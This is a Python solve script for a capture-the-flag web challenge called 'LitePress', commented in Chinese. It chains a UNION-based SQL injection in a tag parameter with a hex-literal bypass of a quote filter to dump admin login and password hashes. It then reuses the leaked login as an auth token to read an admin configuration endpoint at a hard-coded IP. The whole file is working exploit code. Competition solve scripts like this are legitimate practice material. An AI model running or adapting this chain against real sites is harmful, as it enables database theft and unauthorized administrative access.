# -*- coding: utf-8 -*-
"""
LitePress (ISCTF 2026, web, 999pts) 完整利用链 —— 从零到 flag

链路:
  1. GET /?tag=<SQLi>  标签页 raw 拼接 SQL（单引号被中间件剥掉，用 hex 字面量绕）
     → 6 列 UNION → 读 admins 表拿到 user_login
  2. GET /lp-json/lp/v2/admin/options 带上 X-LP-Token: <user_login>
     → 后台凭据校验拿 user_login 当 token 比对（大小写不敏感 + trim），直接放行
  3. 响应体就是后台配置，flag 在里面

用法: python solve.py
"""
import re
import sys
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Connection": "close"}

# tag 页取列 1（渲染进 <a href="/?p=VALUE">）和列 2（渲染成标题）
ROW_RE = re.compile(r'<a href="/\?p=([^"]*)"[^>]*>(.*?)</a>', re.S)
ERR_RE = re.compile(r'(?:Fatal error|Warning|Uncaught).{0,400}', re.S)


def sqli(expr, session):
    """把 expr 塞进 UNION 的列 1，返回该格子的字符串值。"""
    payload = "and 1=2 union select %s,0x4D4B,3,4,5,6-- -" % expr
    r = session.get(BASE + "/", params={"tag": payload}, headers=UA, timeout=20)
    rows = ROW_RE.findall(r.text)
    if rows:
        return rows[0][0]
    err = ERR_RE.search(r.text)
    raise RuntimeError("SQLi failed: %s" % (err.group(0)[:300] if err else r.text[:300]))


def hexblob(expr, session):
    """hex() 包一层再解码，规避单引号过滤且能拿准确字节。"""
    return bytes.fromhex(sqli("hex(%s)" % expr, session)).decode("utf-8", "replace")


def main():
    s = requests.Session()

    print("[*] step 1: 标签页 SQL 注入，读 admins 表")
    user_login = hexblob("(select user_login from admins limit 1)", s)
    user_pass = hexblob("(select user_pass from admins limit 1)", s)
    print("    user_login = %r" % user_login)
    print("    user_pass  = %r" % user_pass)

    print("[*] step 2: X-LP-Token 带 user_login 打 admin/options")
    r = s.get(BASE + "/lp-json/lp/v2/admin/options",
              headers={**UA, "X-LP-Token": user_login}, timeout=20)
    print("    HTTP %d  %s" % (r.status_code, r.text[:200]))

    m = re.search(r'ISCTF\{[^}]+\}', r.text)
    if not m:
        print("[-] 没拿到 flag，响应如上")
        return 1
    print("\n[+] FLAG = %s" % m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
